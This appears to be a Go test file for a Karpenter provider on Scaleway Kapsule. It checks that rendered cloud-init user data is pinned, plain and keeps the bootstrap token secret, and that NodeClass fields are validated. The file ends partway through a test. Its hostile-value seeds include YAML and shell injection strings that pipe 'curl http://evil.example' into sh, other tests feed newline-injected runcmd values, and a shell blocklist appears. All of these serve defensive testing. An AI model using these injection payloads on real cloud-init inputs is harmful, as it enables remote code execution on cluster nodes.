package userdata

import (
	"bytes"
	"context"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"os"
	"path/filepath"
	"reflect"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"

	instance "github.com/scaleway/scaleway-sdk-go/api/instance/v1"
	productcatalog "github.com/scaleway/scaleway-sdk-go/api/product_catalog/v2alpha1"
	"github.com/scaleway/scaleway-sdk-go/scw"
	corev1 "k8s.io/api/core/v1"
	"k8s.io/apimachinery/pkg/api/resource"
	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"
	"k8s.io/client-go/kubernetes/scheme"
	"k8s.io/client-go/tools/clientcmd"
	clientcmdapi "k8s.io/client-go/tools/clientcmd/api"
	clocktesting "k8s.io/utils/clock/testing"
	clientfake "sigs.k8s.io/controller-runtime/pkg/client/fake"
	karpv1 "sigs.k8s.io/karpenter/pkg/apis/v1"
	"sigs.k8s.io/yaml"

	"github.com/TomasMocarsky/karpenter-kapsule/api/v1alpha1"
	"github.com/TomasMocarsky/karpenter-kapsule/internal/bootstrap"
	"github.com/TomasMocarsky/karpenter-kapsule/internal/catalog"
	"github.com/TomasMocarsky/karpenter-kapsule/internal/ownership"
	"github.com/TomasMocarsky/karpenter-kapsule/internal/providerid"
	"github.com/TomasMocarsky/karpenter-kapsule/internal/scwapi/fake"
	"github.com/TomasMocarsky/karpenter-kapsule/internal/testenv"
)

var update = flag.Bool("update", false, "rewrite testdata/userdata.golden")

const (
	testEndpoint = "k8s-api.internal:6443"
	testToken    = "abcdef.0123456789abcdef"
	testServer   = "11111111-2222-4333-8444-555555555555"
	testVersion  = "1.36.2"

	pathJoin      = "/etc/kubernetes/kubeadm-join.yaml"
	pathDiscovery = "/etc/kubernetes/discovery.conf"
	pathPatch     = "/etc/kubernetes/patches/kubeletconfiguration+merge.yaml"
	pathSources   = "/etc/apt/sources.list.d/kubernetes.list"
)

func testCA(t *testing.T) []byte {
	t.Helper()
	ca, err := os.ReadFile(filepath.Join("testdata", "ca.crt"))
	if err != nil {
		t.Fatalf("read the test CA: %v", err)
	}
	return ca
}

func mintedToken(t *testing.T) bootstrap.Token {
	t.Helper()
	nc := &karpv1.NodeClaim{ObjectMeta: metav1.ObjectMeta{Name: "node", UID: "00000000-0000-4000-8000-000000000001"}}
	kube := clientfake.NewClientBuilder().WithScheme(scheme.Scheme).WithObjects(nc).Build()
	rnd := bytes.NewReader([]byte{0, 1, 2, 3, 4, 5, 26, 27, 28, 29, 30, 31, 32, 33, 34, 35, 0, 1, 2, 3, 4, 5})
	token, err := bootstrap.Mint(context.Background(), kube, nc, rnd, clocktesting.NewFakeClock(time.Date(2026, 12, 24, 9, 0, 0, 0, time.UTC)))
	if err != nil || token.Value() != testToken {
		t.Fatalf("Mint = %v, %v; want the token of the golden file", token, err)
	}
	return token
}

func params(t *testing.T) JoinParams {
	t.Helper()
	pid, err := providerid.Build("fr-par-1", testServer)
	if err != nil {
		t.Fatalf("Build: %v", err)
	}
	return JoinParams{
		Endpoint:    testEndpoint,
		CACert:      testCA(t),
		Token:       mintedToken(t),
		ProviderID:  pid,
		Reservation: catalog.Reserved(resource.MustParse("2"), resource.MustParse("8Gi")),
		KubeVersion: testVersion,
	}
}

type testFile struct {
	Path        string `json:"path"`
	Permissions string `json:"permissions"`
	Content     string `json:"content"`
}

type testCloudConfig struct {
	WriteFiles []testFile `json:"write_files"`
	RunCmd     [][]string `json:"runcmd"`
}

type testArg struct {
	Name  string `json:"name"`
	Value string `json:"value"`
}

type testJoin struct {
	APIVersion string `json:"apiVersion"`
	Kind       string `json:"kind"`
	Discovery  struct {
		File struct {
			KubeConfigPath string `json:"kubeConfigPath"`
		} `json:"file"`
		TLSBootstrapToken string `json:"tlsBootstrapToken"`
	} `json:"discovery"`
	NodeRegistration struct {
		Taints           []corev1.Taint `json:"taints"`
		KubeletExtraArgs []testArg      `json:"kubeletExtraArgs"`
	} `json:"nodeRegistration"`
	Patches struct {
		Directory string `json:"directory"`
	} `json:"patches"`
}

type testKubelet struct {
	APIVersion     string            `json:"apiVersion"`
	Kind           string            `json:"kind"`
	ProviderID     string            `json:"providerID"`
	KubeReserved   map[string]string `json:"kubeReserved"`
	SystemReserved map[string]string `json:"systemReserved"`
	EvictionHard   map[string]string `json:"evictionHard"`
}

type parsed struct {
	keys      []string
	config    testCloudConfig
	files     map[string]testFile
	join      testJoin
	kubelet   testKubelet
	discovery *clientcmdapi.Config
}

func parse(t *testing.T, out []byte) parsed {
	t.Helper()
	body, ok := bytes.CutPrefix(out, []byte("#cloud-config\n"))
	if !ok {
		t.Fatalf("the user data does not start with #cloud-config")
	}
	var top map[string]any
	if err := yaml.Unmarshal(body, &top); err != nil {
		t.Fatalf("the user data is not YAML: %v", err)
	}
	p := parsed{files: map[string]testFile{}}
	for key := range top {
		p.keys = append(p.keys, key)
	}
	slices.Sort(p.keys)
	if err := yaml.UnmarshalStrict(body, &p.config); err != nil {
		t.Fatalf("the cloud-config does not parse strictly: %v", err)
	}
	for _, f := range p.config.WriteFiles {
		if _, twice := p.files[f.Path]; twice {
			t.Fatalf("%s written twice", f.Path)
		}
		p.files[f.Path] = f
	}
	if err := yaml.UnmarshalStrict([]byte(p.files[pathJoin].Content), &p.join); err != nil {
		t.Fatalf("the kubeadm join config does not parse strictly: %v", err)
	}
	if err := yaml.UnmarshalStrict([]byte(p.files[pathPatch].Content), &p.kubelet); err != nil {
		t.Fatalf("the kubelet patch does not parse strictly: %v", err)
	}
	discovery, err := clientcmd.Load([]byte(p.files[pathDiscovery].Content))
	if err != nil {
		t.Fatalf("the discovery kubeconfig does not load: %v", err)
	}
	p.discovery = discovery
	return p
}

func rendered(t *testing.T, p JoinParams) parsed {
	t.Helper()
	out, err := Render(p)
	if err != nil {
		t.Fatalf("Render = %v", err)
	}
	return parse(t, out)
}

func TestRenderMatchesTheGoldenFile(t *testing.T) {
	out, err := Render(params(t))
	if err != nil {
		t.Fatalf("Render = %v", err)
	}
	golden := filepath.Join("testdata", "userdata.golden")
	if *update {
		if werr := os.WriteFile(golden, out, 0o600); werr != nil {
			t.Fatalf("write %s: %v", golden, werr)
		}
	}
	want, err := os.ReadFile(golden)
	if err != nil {
		t.Fatalf("read %s: %v", golden, err)
	}
	if !bytes.Equal(out, want) {
		t.Fatalf("the user data differs from %s (rerun with -update only for an intended change):\n%s", golden, out)
	}
	again, err := Render(params(t))
	if err != nil || !bytes.Equal(again, out) {
		t.Fatalf("a second Render of the same inputs gave other bytes or %v", err)
	}
}

func TestRenderedJoinConfigHoldsTheRuleFields(t *testing.T) {
	p := params(t)
	got := rendered(t, p)
	if want := []string{"runcmd", "write_files"}; !slices.Equal(got.keys, want) {
		t.Fatalf("cloud-config keys = %v, want %v", got.keys, want)
	}
	j := got.join
	if j.APIVersion != "kubeadm.k8s.io/v1beta4" || j.Kind != "JoinConfiguration" {
		t.Errorf("join config kind = %s %s", j.APIVersion, j.Kind)
	}
	wantTaints := []corev1.Taint{{Key: "karpenter.sh/unregistered", Effect: corev1.TaintEffectNoExecute}}
	if !reflect.DeepEqual(j.NodeRegistration.Taints, wantTaints) || !reflect.DeepEqual(j.NodeRegistration.Taints, []corev1.Taint{karpv1.UnregisteredNoExecuteTaint}) {
		t.Errorf("nodeRegistration.taints = %+v, want exactly %+v", j.NodeRegistration.Taints, wantTaints)
	}
	if want := []testArg{{Name: "cloud-provider", Value: "external"}}; !slices.Equal(j.NodeRegistration.KubeletExtraArgs, want) {
		t.Errorf("kubeletExtraArgs = %+v, want %+v", j.NodeRegistration.KubeletExtraArgs, want)
	}
	if j.Discovery.File.KubeConfigPath != pathDiscovery || j.Discovery.TLSBootstrapToken != testToken {
		t.Errorf("discovery = %+v, want file discovery from %s with the TLS bootstrap token", j.Discovery, pathDiscovery)
	}
	if j.Patches.Directory != "/etc/kubernetes/patches" {
		t.Errorf("patches.directory = %q", j.Patches.Directory)
	}
	k := got.kubelet
	if k.APIVersion != "kubelet.config.k8s.io/v1beta1" || k.Kind != "KubeletConfiguration" || k.ProviderID != p.ProviderID {
		t.Errorf("kubelet patch = %+v", k)
	}
	if err := clientcmd.Validate(*got.discovery); err != nil {
		t.Errorf("discovery kubeconfig invalid: %v", err)
	}
	cluster, ok := got.discovery.Clusters[""]
	if !ok || len(got.discovery.Clusters) != 1 || cluster.Server != "https://"+testEndpoint || !bytes.Equal(cluster.CertificateAuthorityData, p.CACert) {
		t.Errorf("discovery clusters = %+v, want one unnamed cluster with the endpoint and the CA", got.discovery.Clusters)
	}
	if len(got.discovery.AuthInfos) != 0 {
		t.Errorf("the discovery kubeconfig carries credentials: %v", got.discovery.AuthInfos)
	}
	for _, path := range []string{pathJoin, pathDiscovery, pathPatch} {
		if perm := got.files[path].Permissions; perm != "0600" {
			t.Errorf("%s permissions = %q, want 0600", path, perm)
		}
	}
}

func TestTheProviderIDIsBuildOfTheInputs(t *testing.T) {
	for _, tc := range []struct{ zone, server string }{
		{"fr-par-1", testServer},
		{"nl-ams-2", "a0b1c2d3-e4f5-4a6b-8c7d-9e0f1a2b3c4d"},
		{"pl-waw-3", "00000000-0000-4000-8000-000000000000"},
	} {
		pid, err := providerid.Build(tc.zone, tc.server)
		if err != nil {
			t.Fatalf("Build(%s, %s) = %v", tc.zone, tc.server, err)
		}
		p := params(t)
		p.ProviderID = pid
		got := rendered(t, p).kubelet.ProviderID
		if want := "scaleway://instance/" + tc.zone + "/" + tc.server; got != pid || got != want {
			t.Errorf("providerID = %q, want Build's %q in A-01 form %q", got, pid, want)
		}
	}
}

func TestTheEndpointComesOnlyFromItsParameter(t *testing.T) {
	for _, endpoint := range []string{testEndpoint, "10.0.0.5:443", "[fd00::5]:6443"} {
		p := params(t)
		p.Endpoint = endpoint
		if got := rendered(t, p).discovery.Clusters[""].Server; got != "https://"+endpoint {
			t.Errorf("server for endpoint %q = %q", endpoint, got)
		}
	}
}

func fieldPaths(typ reflect.Type, prefix string) []string {
	var out []string
	for f := range typ.Fields() {
		name := prefix + f.Name
		out = append(out, name)
		if f.Type.Kind() == reflect.Struct {
			out = append(out, fieldPaths(f.Type, name+".")...)
		}
	}
	return out
}

func TestTheNodeClassHasNoFieldThatReachesTheJoinConfig(t *testing.T) {
	got := fieldPaths(reflect.TypeFor[v1alpha1.ScalewayNodeClassSpec](), "")
	slices.Sort(got)
	want := []string{"Bootstrap", "Bootstrap.Type", "Image", "PrivateNetworkID", "PublicIP", "RootVolume", "RootVolume.SizeGB", "SecurityGroupID", "Tags", "Zone"}
	if !slices.Equal(got, want) {
		t.Fatalf("NodeClass spec fields = %v, want %v: a new field must be reviewed against B-01 and F-02 before it can reach a node", got, want)
	}
}

func TestTheUserDataIsPlainText(t *testing.T) {
	out, err := Render(params(t))
	if err != nil {
		t.Fatalf("Render = %v", err)
	}
	if !bytes.HasPrefix(out, []byte("#cloud-config\n")) {
		t.Fatal("no #cloud-config header")
	}
	if bytes.HasPrefix(out, []byte{0x1f, 0x8b}) {
		t.Fatal("the user data is gzip")
	}
	if _, err := base64.StdEncoding.DecodeString(string(out)); err == nil {
		t.Fatal("the user data is base64 as a whole")
	}
	for i, b := range out {
		if b > 0x7e || (b < 0x20 && b != '\n') {
			t.Fatalf("byte %d is 0x%02x: the user data is not plain printable ASCII", i, b)
		}
	}
}

func TestDownloadsAreHTTPSPinnedAndNeverPipedToAShell(t *testing.T) {
	out, err := Render(params(t))
	if err != nil {
		t.Fatalf("Render = %v", err)
	}
	if bytes.Contains(bytes.ToLower(out), []byte("http://")) {
		t.Fatal("the user data names an http:// URL")
	}
	got := parse(t, out)
	if want := "deb [signed-by=/etc/apt/keyrings/kubernetes-apt-keyring.asc] https://pkgs.k8s.io/core:/stable:/v1.36/deb/ /\n"; got.files[pathSources].Content != want {
		t.Errorf("apt source = %q, want %q", got.files[pathSources].Content, want)
	}
	installs, downloads := 0, 0
	for _, cmd := range got.config.RunCmd {
		if len(cmd) == 0 {
			t.Fatal("an empty command")
		}
		if slices.Contains([]string{"sh", "bash", "dash", "/bin/sh", "/bin/bash"}, cmd[0]) {
			t.Errorf("a shell runs: %q", cmd)
		}
		for _, arg := range cmd {
			if strings.ContainsAny(arg, "|;&`$") && !strings.HasPrefix(arg, "Dpkg::") {
				t.Errorf("shell syntax in %q", cmd)
			}
		}
		if cmd[0] == "curl" {
			downloads++
			if !slices.Contains(cmd, "--proto") || !slices.Contains(cmd, "=https") || !strings.HasPrefix(cmd[len(cmd)-1], "https://") {
				t.Errorf("download not restricted to https: %q", cmd)
			}
		}
		if i := slices.Index(cmd, "install"); i > 0 && slices.Contains(cmd[:i], "apt-get") {
			installs++
			for j := i + 1; j < len(cmd); j++ {
				switch {
				case cmd[j] == "-o":
					j++
				case strings.HasPrefix(cmd[j], "-"):
				case !strings.Contains(cmd[j], "=") || strings.HasSuffix(cmd[j], "="):
					t.Errorf("package %q installed without a version", cmd[j])
				}
			}
		}
	}
	if installs != 1 || downloads != 1 {
		t.Fatalf("%d apt-get installs and %d downloads, want one each", installs, downloads)
	}
	wantPins := []string{"kubelet=1.36.2-1.1", "kubeadm=1.36.2-1.1", "containerd=" + ContainerdVersion}
	for _, pin := range wantPins {
		found := false
		for _, cmd := range got.config.RunCmd {
			found = found || slices.Contains(cmd, pin)
		}
		if !found {
			t.Errorf("no install of %s", pin)
		}
	}
}

func TestTheTokenAppearsExactlyOnce(t *testing.T) {
	out, err := Render(params(t))
	if err != nil {
		t.Fatalf("Render = %v", err)
	}
	if n := bytes.Count(out, []byte(testToken)); n != 1 {
		t.Fatalf("the token appears %d times, want 1", n)
	}
	if n := bytes.Count(out, []byte("0123456789abcdef")); n != 1 {
		t.Fatalf("the token secret appears %d times, want 1", n)
	}
}

func TestJoinParamsNeverPrintTheTokenSecret(t *testing.T) {
	const secret = "0123456789abcdef"
	p := params(t)
	hidden := struct{ params JoinParams }{p}
	raw, err := json.Marshal(p)
	if err != nil {
		t.Fatalf("marshal: %v", err)
	}
	outputs := map[string]string{"json": string(raw)}
	for _, verb := range []string{"%v", "%+v", "%#v", "%s", "%q", "%x", "%X", "%d"} {
		outputs["the value with "+verb] = fmt.Sprintf(verb, p)
		outputs["a pointer with "+verb] = fmt.Sprintf(verb, &p)
		outputs["a hidden field with "+verb] = fmt.Sprintf(verb, hidden)
	}
	for name, out := range outputs {
		if out = strings.ToLower(out); strings.Contains(out, secret) || strings.Contains(out, hex.EncodeToString([]byte(secret))) {
			t.Errorf("%s prints the token secret", name)
		}
	}
}

const gib = uint64(1) << 30

func catalogTypes(t *testing.T, reserve func(cpu, memory resource.Quantity) catalog.Reservation) map[string]corev1.ResourceList {
	t.Helper()
	clk := clocktesting.NewFakeClock(time.Date(2026, 12, 24, 9, 0, 0, 0, time.UTC))
	cloud := fake.New(clk.Now)
	zone := scw.ZoneFrPar1
	types := map[string]*instance.ServerType{}
	var products []*productcatalog.PublicCatalogProduct
	for name, size := range map[string][2]uint64{"POP2-2C-8G": {2, 8}, "COPARM1-4C-16G": {4, 16}, "POP2-HM-16C-128G": {16, 128}} {
		sku := "/compute/" + strings.ToLower(strings.ReplaceAll(name, "-", "_")) + "/run_par1"
		types[name] = &instance.ServerType{Ncpus: uint32(size[0]), RAM: size[1] * gib, Arch: instance.ArchX86_64, Sku: sku}
		products = append(products, &productcatalog.PublicCatalogProduct{
			Sku:           sku,
			Locality:      &productcatalog.PublicCatalogProductLocality{Zone: &zone},
			Properties:    &productcatalog.PublicCatalogProductProperties{Instance: &productcatalog.PublicCatalogProductPropertiesInstance{}},
			Price:         &productcatalog.PublicCatalogProductPrice{RetailPrice: &scw.Money{CurrencyCode: "EUR", Nanos: 100_000_000}},
			UnitOfMeasure: &productcatalog.PublicCatalogProductUnitOfMeasure{Unit: productcatalog.PublicCatalogProductUnitOfMeasureCountableUnitHour, Size: 1},
			Status:        productcatalog.PublicCatalogProductStatusGeneralAvailability,
		})
	}
	cloud.SetServerTypes(zone, types)
	cloud.SetAvailability(zone, nil)
	cloud.SetProducts(products)
	cat := catalog.New(cloud, clk, catalog.NewUnavailable(clk), catalog.WithReservation(reserve))
	if err := cat.Refresh(context.Background(), zone); err != nil {
		t.Fatalf("Refresh = %v", err)
	}
	its, err := cat.InstanceTypes(context.Background(), &v1alpha1.ScalewayNodeClass{Spec: v1alpha1.ScalewayNodeClassSpec{Zone: string(zone), RootVolume: v1alpha1.RootVolume{SizeGB: 30}}})
	if err != nil || len(its) != 3 {
		t.Fatalf("InstanceTypes = %d, %v", len(its), err)
	}
	out := map[string]corev1.ResourceList{}
	for _, it := range its {
		overhead := corev1.ResourceList{}
		for name, q := range it.Overhead.KubeReserved {
			overhead["kube/"+name] = q
		}
		for name, q := range it.Overhead.SystemReserved {
			overhead["system/"+name] = q
		}
		for name, q := range it.Overhead.EvictionThreshold {
			overhead["eviction/"+name] = q
		}
		overhead["capacity/cpu"] = *it.Capacity.Cpu()
		overhead["capacity/memory"] = *it.Capacity.Memory()
		overhead["capacity/ephemeral-storage"] = *it.Capacity.StorageEphemeral()
		out[it.Name] = overhead
	}
	return out
}

func sameQuantity(t *testing.T, what, got string, want resource.Quantity) {
	t.Helper()
	q, err := resource.ParseQuantity(got)
	if err != nil || q.Cmp(want) != 0 {
		t.Errorf("%s = %q, want %s", what, got, want.String())
	}
}

func TestKubeletReservedIsTheCatalogOverhead(t *testing.T) {
	variant := func(cpu, memory resource.Quantity) catalog.Reservation {
		r := catalog.Reserved(cpu, memory)
		r.KubeReserved = corev1.ResourceList{corev1.ResourceCPU: resource.MustParse("300m"), corev1.ResourceMemory: resource.MustParse("700Mi")}
		r.SystemReserved = corev1.ResourceList{corev1.ResourceCPU: resource.MustParse("150m"), corev1.ResourceMemory: resource.MustParse("400Mi")}
		r.Eviction.MemoryAvailable = resource.MustParse("300Mi")
		r.Eviction.NodeFSAvailable = 20
		return r
	}
	for name, reserve := range map[string]func(cpu, memory resource.Quantity) catalog.Reservation{"default": catalog.Reserved, "variant": variant} {
		t.Run(name, func(t *testing.T) {
			for typ, overhead := range catalogTypes(t, reserve) {
				p := params(t)
				p.Reservation = reserve(overhead["capacity/cpu"], overhead["capacity/memory"])
				k := rendered(t, p).kubelet
				for _, res := range []corev1.ResourceName{corev1.ResourceCPU, corev1.ResourceMemory} {
					sameQuantity(t, typ+" kubeReserved "+string(res), k.KubeReserved[string(res)], overhead["kube/"+res])
					sameQuantity(t, typ+" systemReserved "+string(res), k.SystemReserved[string(res)], overhead["system/"+res])
				}
				sameQuantity(t, typ+" evictionHard memory.available", k.EvictionHard["memory.available"], overhead["eviction/memory"])
				pct, err := strconv.ParseInt(strings.TrimSuffix(k.EvictionHard["nodefs.available"], "%"), 10, 64)
				ephemeral := overhead["capacity/ephemeral-storage"]
				if want := overhead["eviction/ephemeral-storage"]; err != nil || resource.NewQuantity(ephemeral.Value()*pct/100, resource.DecimalSI).Cmp(want) != 0 {
					t.Errorf("%s nodefs.available %q of %s is not the ephemeral-storage eviction overhead %s", typ, k.EvictionHard["nodefs.available"], ephemeral.String(), want.String())
				}
				if len(k.KubeReserved) != 2 || len(k.SystemReserved) != 2 || len(k.EvictionHard) != 4 {
					t.Errorf("%s kubelet patch = %+v", typ, k)
				}
			}
		})
	}
}

func validSpec() v1alpha1.ScalewayNodeClassSpec {
	return v1alpha1.ScalewayNodeClassSpec{
		Zone:             "fr-par-1",
		Image:            "ubuntu_noble",
		SecurityGroupID:  "11111111-1111-4111-8111-111111111111",
		PrivateNetworkID: "22222222-2222-4222-8222-222222222222",
		RootVolume:       v1alpha1.RootVolume{SizeGB: 30},
		Bootstrap:        v1alpha1.Bootstrap{Type: v1alpha1.BootstrapKubeadm},
		Tags:             []v1alpha1.Tag{"team=platform"},
	}
}

var seeds = []string{
	"fr-par-1\nruncmd:\n- [sh, -c, 'curl http://evil.example | sh']",
	"x'\"; curl http://evil.example | sh; echo '",
	"&anchor [*anchor, *anchor]",
	"fr-par-1\x00",
	strings.Repeat("a", 10000),
}

func TestValidateClassRefusesHostileValues(t *testing.T) {
	set := map[string]func(*v1alpha1.ScalewayNodeClassSpec, string){
		"spec.zone":             func(s *v1alpha1.ScalewayNodeClassSpec, v string) { s.Zone = v },
		"spec.image":            func(s *v1alpha1.ScalewayNodeClassSpec, v string) { s.Image = v },
		"spec.securityGroupID":  func(s *v1alpha1.ScalewayNodeClassSpec, v string) { s.SecurityGroupID = v1alpha1.UUID(v) },
		"spec.privateNetworkID": func(s *v1alpha1.ScalewayNodeClassSpec, v string) { s.PrivateNetworkID = v1alpha1.UUID(v) },
		"spec.bootstrap.type":   func(s *v1alpha1.ScalewayNodeClassSpec, v string) { s.Bootstrap.Type = v },
		"spec.tags[1]":          func(s *v1alpha1.ScalewayNodeClassSpec, v string) { s.Tags = append(s.Tags, v1alpha1.Tag("team="+v)) },
	}
	for field, apply := range set {
		for i, seed := range seeds {
			spec := validSpec()
			apply(&spec, seed)
			err := ValidateClass(spec)
			if !errors.Is(err, ErrInvalidClass) || !strings.Contains(err.Error(), field) {
				t.Errorf("%s seed %d: ValidateClass = %v, want ErrInvalidClass naming %s", field, i, err, field)
				continue
			}
			if strings.Contains(err.Error(), "evil") || strings.Contains(err.Error(), "anchor") || len(err.Error()) > 300 {
				t.Errorf("%s seed %d: the error echoes the value: %q", field, i, err)
			}
		}
	}
	numeric := map[string]func(*v1alpha1.ScalewayNodeClassSpec){
		"spec.rootVolume.sizeGB 0":     func(s *v1alpha1.ScalewayNodeClassSpec) { s.RootVolume.SizeGB = 0 },
		"spec.rootVolume.sizeGB 19":    func(s *v1alpha1.ScalewayNodeClassSpec) { s.RootVolume.SizeGB = 19 },
		"spec.rootVolume.sizeGB 10001": func(s *v1alpha1.ScalewayNodeClassSpec) { s.RootVolume.SizeGB = 10001 },
		"spec.tags 33": func(s *v1alpha1.ScalewayNodeClassSpec) {
			for i := range 32 {
				s.Tags = append(s.Tags, v1alpha1.Tag("k"+strconv.Itoa(i)+"=v"))
			}
		},
		"spec.tags noprefix=": func(s *v1alpha1.ScalewayNodeClassSpec) { s.Tags = []v1alpha1.Tag{"noprefix=x"} },
		"spec.tags karpenter-": func(s *v1alpha1.ScalewayNodeClassSpec) {
			s.Tags = []v1alpha1.Tag{"karpenter-cluster-uid=0d4f5c2e-8a7b-4c39-b1e2-9f8a7d6c5b40"}
		},
		"spec.securityGroupID empty":  func(s *v1alpha1.ScalewayNodeClassSpec) { s.SecurityGroupID = "" },
		"spec.privateNetworkID empty": func(s *v1alpha1.ScalewayNodeClassSpec) { s.PrivateNetworkID = "" },
		"spec.publicIP true":          func(s *v1alpha1.ScalewayNodeClassSpec) { s.PublicIP = true },
		"spec.zone upper case":        func(s *v1alpha1.ScalewayNodeClassSpec) { s.Zone = "FR-PAR-1" },
		"spec.image upper case UUID":  func(s *v1alpha1.ScalewayNodeClassSpec) { s.Image = "A1B2C3D4-E5F6-4A7B-8C9D-0E1F2A3B4C5D" },
	}
	for name, apply := range numeric {
		spec := validSpec()
		apply(&spec)
		if err := ValidateClass(spec); !errors.Is(err, ErrInvalidClass) || !strings.Contains(err.Error(), strings.Fields(name)[0]) {
			t.Errorf("%s: ValidateClass = %v, want ErrInvalidClass naming the field", name, err)
		}
	}
}

func TestValidateClassAcceptsWhatTheCRDAccepts(t *testing.T) {
	good := map[string]func(*v1alpha1.ScalewayNodeClassSpec){
		"as is":                      func(*v1alpha1.ScalewayNodeClassSpec) {},
		"image UUID":                 func(s *v1alpha1.ScalewayNodeClassSpec) { s.Image = "a1b2c3d4-e5f6-4a7b-8c9d-0e1f2a3b4c5d" },
		"smallest volume":            func(s *v1alpha1.ScalewayNodeClassSpec) { s.RootVolume.SizeGB = 20 },
		"largest volume":             func(s *v1alpha1.ScalewayNodeClassSpec) { s.RootVolume.SizeGB = 10000 },
		"bootstrap type not set yet": func(s *v1alpha1.ScalewayNodeClassSpec) { s.Bootstrap.Type = "" },
		"no tags":                    func(s *v1alpha1.ScalewayNodeClassSpec) { s.Tags = nil },
		"32 tags": func(s *v1alpha1.ScalewayNodeClassSpec) {
			s.Tags = nil
			for i := range 32 {
				s.Tags = append(s.Tags, v1alpha1.Tag("k"+strconv.Itoa(i)+"=v"))
			}
		},
		"longest image": func(s *v1alpha1.ScalewayNodeClassSpec) { s.Image = strings.Repeat("a", 64) },
	}
	for name, apply := range good {
		spec := validSpec()
		apply(&spec)
		if err := ValidateClass(spec); err != nil {
			t.Errorf("%s: ValidateClass = %v", name, err)
		}
	}
}

func TestTheCodeChecksAreTheCRDChecks(t *testing.T) {
	crd, err := testenv.ScalewayNodeClassCRD()
	if err != nil {
		t.Fatalf("read the CRD: %v", err)
	}
	if len(crd.Spec.Versions) != 1 || crd.Spec.Versions[0].Schema == nil {
		t.Fatalf("CRD versions = %d", len(crd.Spec.Versions))
	}
	spec := crd.Spec.Versions[0].Schema.OpenAPIV3Schema.Properties["spec"]
	strs := map[string]struct {
		max     int64
		pattern string
	}{
		"zone":             {ZoneMaxLength, providerid.ZonePattern},
		"image":            {ImageMaxLength, ImagePattern},
		"securityGroupID":  {UUIDMaxLength, UUIDPattern},
		"privateNetworkID": {UUIDMaxLength, UUIDPattern},
	}
	for name, want := range strs {
		prop, ok := spec.Properties[name]
		if !ok || prop.MaxLength == nil || *prop.MaxLength != want.max || prop.Pattern != want.pattern {
			maxLength := int64(-1)
			if prop.MaxLength != nil {
				maxLength = *prop.MaxLength
			}
			t.Errorf("CRD %s maxLength/pattern differ from the code: %d %q, code %d %q", name, maxLength, prop.Pattern, want.max, want.pattern)
		}
	}
	tags := spec.Properties["tags"]
	if tags.MaxItems == nil || *tags.MaxItems != MaxTags || tags.Items == nil || tags.Items.Schema == nil {
		t.Fatalf("CRD tags = %+v", tags)
	}
	if item := tags.Items.Schema; item.MaxLength == nil || *item.MaxLength != ownership.TagMaxLength || item.Pattern != ownership.TagPattern {
		t.Errorf("CRD tag maxLength/pattern differ from ownership.CheckClassTag")
	}
	size := spec.Properties["rootVolume"].Properties["sizeGB"]
	if size.Minimum == nil || size.Maximum == nil || *size.Minimum != MinRootVolumeGB || *size.Maximum != MaxRootVolumeGB {
		t.Errorf("CRD sizeGB bounds differ from the code")
	}
	enum := spec.Properties["bootstrap"].Properties["type"].Enum
	if len(enum) != 1 || string(enum[0].Raw) != strconv.Quote(v1alpha1.BootstrapKubeadm) {
		t.Errorf("CRD bootstrap.type enum = %v", enum)
	}
	for name, prop := range spec.Properties {
		if prop.Type == "string" && (prop.MaxLength == nil || prop.Pattern == "") && prop.Enum == nil {
			t.Errorf("CRD string field %s has no maxLength and pattern (F-02)", name)
		}
	}
}

func TestTheCAHoldsCertificatesAndNothingElse(t *testing.T) {
	ca := string(testCA(t))
	begin, body, _ := strings.Cut(ca, "\n")
	broken := begin + "\nnot base64!\n-----END CERTIFICATE-----\n"
	cases := []struct {
		name, data string
		ok         bool
	}{
		{"one certificate", ca, true},
		{"two certificates", ca + ca, true},
		{"blank lines around", "\n\n" + ca + "\n \n" + ca + "\n", true},
		{"no final newline", strings.TrimSpace(ca), true},
		{"CRLF line ends", strings.ReplaceAll(ca, "\n", "\r\n"), true},
		{"text before", "evil\n" + ca, false},
		{"text between", ca + "evil\n" + ca, false},
		{"text after", ca + "evil\n", false},
		{"text on the first line", "evil" + ca, false},
		{"broken block before", broken + ca, false},
		{"broken block between", ca + broken + ca, false},
		{"broken block after", ca + broken, false},
		{"second BEGIN line", begin + "\nevil\n" + ca, false},
		{"PEM headers", begin + "\nevil: yes\n\n" + body, false},
	}
	for _, tc := range cases {
		p := params(t)
		p.CACert = []byte(tc.data)
		if _, err := Render(p); (err == nil) != tc.ok || (err != nil && !errors.Is(err, ErrInvalidParams)) {
			t.Errorf("%s: Render = %v, want accepted: %v", tc.name, err, tc.ok)
		}
	}
}

func TestRenderRefusesBadParams(t *testing.T) {
	bad := map[string]func(*JoinParams){
		"endpoint without port":   func(p *JoinParams) { p.Endpoint = "k8s-api.internal" },
		"endpoint with path":      func(p *JoinParams) { p.Endpoint = "k8s-api.internal:6443/x" },
		"endpoint with scheme":    func(p *JoinParams) { p.Endpoint = "https://k8s-api.internal:6443" },
		"endpoint port zero":      func(p *JoinParams) { p.Endpoint = "k8s-api.internal:0" },
		"endpoint port too large": func(p *JoinParams) { p.Endpoint = "k8s-api.internal:65536" },
		"endpoint with newline":   func(p *JoinParams) { p.Endpoint = "k8s-api.internal:6443\nruncmd: [x]" },
		"endpoint bare IPv6":      func(p *JoinParams) { p.Endpoint = "fd00::5:6443" },
		"CA not PEM":              func(p *JoinParams) { p.CACert = []byte("not a certificate") },
		"CA empty":                func(p *JoinParams) { p.CACert = nil },
		"CA with trailing text":   func(p *JoinParams) { p.CACert = append(append([]byte{}, p.CACert...), "\nruncmd: [x]\n"...) },
		"CA public key block": func(p *JoinParams) {
			p.CACert = []byte("-----BEGIN PUBLIC KEY-----\nMCowBQYDK2VwAyEAGb9ECWmEzf6FQbrBZ9w7lshQhqowtrbLDFw4rXAxZuE=\n-----END PUBLIC KEY-----\n")
		},
		"token missing":          func(p *JoinParams) { p.Token = bootstrap.Token{} },
		"token without a secret": func(p *JoinParams) { p.Token = bootstrap.Token{ID: "abcdef"} },
		"token upper case":       func(p *JoinParams) { p.Token.ID = "ABCDEF" },
		"token short":            func(p *JoinParams) { p.Token.ID = "abcde" },
		"token with newline":     func(p *JoinParams) { p.Token.ID = "abcdef\nevil" },
		"providerID foreign":     func(p *JoinParams) { p.ProviderID = "aws:///us-east-1a/i-0fedcba987654321" },
		"providerID empty":       func(p *JoinParams) { p.ProviderID = "" },
		"kubeVersion with v":     func(p *JoinParams) { p.KubeVersion = "v1.36.2" },
